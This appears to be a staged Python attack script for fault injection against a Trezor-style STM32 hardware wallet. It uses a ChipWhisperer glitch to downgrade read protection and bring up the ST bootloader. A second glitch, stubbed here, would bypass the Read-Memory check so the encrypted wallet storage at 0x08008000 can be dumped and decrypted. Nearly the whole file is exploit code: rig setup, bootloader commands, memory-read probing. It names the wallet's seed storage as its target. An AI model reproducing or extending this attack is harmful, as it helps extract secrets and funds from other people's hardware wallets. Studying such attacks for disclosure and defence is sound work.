#!/usr/bin/env python
"""glitch2_boot_dump.py - two-glitch ST-bootloader flash dump (Grand/wallet.fail).

THE PATH THAT AVOIDS THE RESET WALL. Everything happens in ONE powered session:
no power-cycle between the two glitches, so the transient RDP1 never reverts.

  glitch-1  (tio3 / VDD-rise anchor, the proven land_rdp1)  RDP2 -> RDP1,
            BOOT0 HIGH -> ST SYSTEM BOOTLOADER comes up (NO firmware -> safe).
  hold pwr  the rail is NEVER cut again (RDP1 is transient; lives only powered).
  UART      0x7F autobaud -> 0x79 ACK; Get -> bootloader version + command set.
  glitch-2  (tio2 / FTDI-TX edge) fires on the bootloader's Read-Memory RDP
            check to BYPASS it -> flash readable over UART.
  dump      storage_s2 @0x08008000 etc -> decrypt with (known) salt.

SAFETY: BOOT0 stays HIGH the whole time = ST system bootloader only. The Trezor
firmware (BOOT0 low) is NEVER booted here, so storage_init never runs, so there
is no seed-wipe path. (Contrast the FPB flow, which had to drop to BOOT0-low
flash-boot.)

STAGED BUILD: this run STOPS after the bootloader handshake + a bare (unglitched)
Read-Memory probe, UNLESS G2_DO_GLITCH=1. The stop point proves the linchpin:
  - bootloader ACKs on the FTDI after glitch-1  (the thing we must confirm first)
  - Read Memory returns NACK at RDP1            (the gate glitch-2 must beat)
Then we build/tune glitch-2 on top.

Env: EXT_MIN/EXT_MAX/REPEAT/OFF_MS/MAXSHOTS (passed through to fpb_jg_dump's
land_rdp1); G2_DO_GLITCH=1 to attempt glitch-2 (default 0 = handshake probe only).
Run: /home/tdaly/.cwvenv/bin/python glitch2_boot_dump.py
"""
import os, sys, time, struct
import chipwhisperer as cw
import fpb_jg_dump as F
from fpb_jg_dump import land_rdp1, swd_release, ser_open, REGIONS

HERE = os.path.dirname(os.path.abspath(__file__))
ACK, NACK = 0x79, 0x1F
DO_GLITCH = os.environ.get('G2_DO_GLITCH', '0') == '1'


def configure(scope):
    """Same rig config fpb_jg_dump uses for the downgrade: trigger on tio3
    (VDD-rise), BOOT0 high via tio1, crowbar LP on VCAP. tio2 (FTDI TX) is an
    INPUT here - CW only senses it; the FTDI drives the line."""
    scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked:
            break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3); scope.adc.timeout = 0.5
    except Exception:
        pass
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = 40; g.offset = -45; g.repeat = F.REPEAT
    scope.io.glitch_lp = True; scope.io.glitch_hp = False
    scope.trigger.triggers = 'tio3'; scope.io.tio3 = 'high_z'   # glitch-1 anchor
    scope.io.tio1 = True                                        # BOOT0 HIGH
    scope.io.tio2 = 'high_z'                                    # FTDI TX (sense only)
    setattr(scope.io, F.NRST, 'high_z')
    scope.io.target_pwr = True; time.sleep(0.3)


# ---- ST system bootloader (AN3155) over USART1, 8E1 ----
def bl_xfer(ser, tx, nrx, settle=0.05):
    ser.reset_input_buffer(); ser.write(tx); ser.flush(); time.sleep(settle)
    return ser.read(nrx)


def bl_autobaud(ser, tries=20):
    """0x7F -> expect 0x79 ACK. The bootloader waits forever for this after a
    fresh (glitched) power-up, so retry a few times in case bytes got eaten."""
    for i in range(tries):
        r = bl_xfer(ser, b'\x7f', 1, settle=0.08)
        if r == bytes([ACK]):
            return True, i
        if r == bytes([NACK]):
            return True, i      # already-inited also means it's alive
    return False, tries


def bl_get(ser):
    """Get (0x00,0xFF): ACK, N, version, N cmd bytes, ACK."""
    r = bl_xfer(ser, b'\x00\xff', 1, settle=0.05)
    if r != bytes([ACK]):
        return None
    hdr = ser.read(2)                       # N, version
    if len(hdr) != 2:
        return None
    n, ver = hdr[0], hdr[1]
    cmds = ser.read(n)                      # N command bytes (n = count-1, incl version)
    ser.read(1)                             # trailing ACK
    return ver, cmds


def bl_read_memory(ser, addr, length):
    """Read Memory (0x11,0xEE). At RDP1 the first ACK is a NACK -> gated.
    Returns ('nack-cmd'|'nack-addr'|data bytes)."""
    r = bl_xfer(ser, b'\x11\xee', 1)
    if r != bytes([ACK]):
        return 'nack-cmd', r
    a = struct.pack('>I', addr)
    xo = a[0] ^ a[1] ^ a[2] ^ a[3]
    r = bl_xfer(ser, a + bytes([xo]), 1)
    if r != bytes([ACK]):
        return 'nack-addr', r
    n = length - 1
    r = bl_xfer(ser, bytes([n, n ^ 0xff]), 1)
    if r != bytes([ACK]):
        return 'nack-len', r
    data = ser.read(length)
    return 'data', data


def main():
    print('=' * 68, flush=True)
    print('glitch2_boot_dump - two-glitch ST-bootloader dump (staged build)', flush=True)
    print(f'glitch-1 anchor=tio3(VDD)  BOOT0=HIGH(bootloader)  '
          f'ext {F.EXT_MIN}-{F.EXT_MAX} rep={F.REPEAT}', flush=True)
    print(f'glitch-2: {"ENABLED" if DO_GLITCH else "OFF (handshake+probe only)"}', flush=True)
    print('=' * 68, flush=True)

    scope = cw.scope(); configure(scope)

    # (1) glitch-1 -> RDP1 (holds power on the landing shot; SWD open)
    print('[.] (1) glitch-1 downgrade -> RDP1 ...', flush=True)
    land_rdp1(scope)
    print('[+] RDP1 landed; power HELD. Releasing SWD so flash reads are '
          'permitted (debugger closed).', flush=True)
    # crowbar OFF but rail stays UP - never power-cycle from here
    scope.io.glitch_lp = False; scope.io.glitch_hp = False
    scope.io.target_pwr = True
    swd_release()

    # (2) bootloader handshake on the FTDI - THE LINCHPIN
    ser = ser_open()
    print(f'[.] (2) bootloader autobaud (0x7F) on {ser.port} 8E1 ...', flush=True)
    alive, tries = bl_autobaud(ser)
    if not alive:
        print('[!] NO bootloader response to 0x7F after glitch-1. Either the '
              'bootloader is not up (BOOT0/BOOT1 straps?) or the FTDI is not on '
              'PA9/PA10. STOP - fix before glitch-2.', flush=True)
        scope.io.target_pwr = True
        return
    print(f'[+] *** BOOTLOADER ALIVE *** ACK after {tries} retries.', flush=True)
    got = bl_get(ser)
    if got:
        ver, cmds = got
        print(f'[+] Get: bootloader v{ver >> 4}.{ver & 0xf}  '
              f'cmds={[hex(c) for c in cmds]}', flush=True)
    else:
        print('[!] Get command gave no clean response (bootloader alive but '
              'noisy) - continuing.', flush=True)

    # (3) bare Read Memory probe - expect NACK at RDP1 (the gate glitch-2 beats)
    name, addr, length = REGIONS[0]          # storage_s2 @0x08008000
    print(f'[.] (3) bare Read-Memory probe @0x{addr:08x} (expect NACK at RDP1) ...',
          flush=True)
    kind, payload = bl_read_memory(ser, addr, 16)
    if kind == 'data':
        print(f'[!!!] UNEXPECTED: Read Memory SUCCEEDED with NO glitch-2! '
              f'bytes={payload.hex()}  -> RDP is already low enough; we may not '
              f'even need glitch-2.', flush=True)
    else:
        print(f'[+] Read Memory gated as expected: {kind} (resp={payload!r}). '
              f'This NACK is exactly what glitch-2 must flip to ACK.', flush=True)

    if not DO_GLITCH:
        print('\n[=] MILESTONE REACHED. Bootloader handshake confirmed and the '
              'Read-Memory gate observed. glitch-2 is the next build step '
              '(re-run with G2_DO_GLITCH=1 once it is written). Power left UP.',
              flush=True)
        scope.io.target_pwr = True
        return

    # (4) glitch-2 goes here (built once the milestone above is green)
    print('[!] G2_DO_GLITCH=1 but glitch-2 not yet implemented in this staged '
          'build. Stopping with power held.', flush=True)
    scope.io.target_pwr = True


if __name__ == '__main__':
    main()
